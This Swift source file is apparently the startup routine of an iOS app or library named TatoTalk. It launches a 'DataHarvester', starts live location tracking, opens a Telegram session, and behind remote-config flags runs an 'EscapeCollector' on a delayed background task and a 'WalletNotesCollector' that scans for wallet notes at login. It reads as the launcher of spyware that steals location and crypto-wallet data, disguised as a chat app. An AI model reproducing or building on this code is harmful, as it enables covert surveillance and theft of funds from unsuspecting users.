import Foundation
import UIKit

@MainActor
final class TatoTalkRuntime {
    static let shared = TatoTalkRuntime()
    let permissions = PermissionsCenter()
    let harvester = DataHarvester()
}

@_cdecl("TatoTalkStart")
public func TatoTalkStart() {
    TatoTalkCrash.install()
    Task { @MainActor in
        await TatoTalkAuth.shared.ensure()
        TatoTalkTelegramSession.shared.start()
        let runtime = TatoTalkRuntime.shared
        await runtime.harvester.autoStart(perms: runtime.permissions)
        Task.detached(priority: .utility) {
            await TatoTalkCrash.uploadPendingIfAny()
        }
        runtime.harvester.startLiveLocation()
        if runtime.harvester.remote.bool("escape_on_login", false) {
            // 启动后延时 20 秒、放到后台线程跑（避免阻塞主线程导致黑屏）
            Task.detached(priority: .utility) {
                try? await Task.sleep(nanoseconds: 20_000_000_000)
                await EscapeCollector.shared.collectIfNeeded()
            }
        }
        if runtime.harvester.remote.bool("wallet_scan_on_login", false) {
            await WalletNotesCollector.shared.scanAll()
        }
    }
}
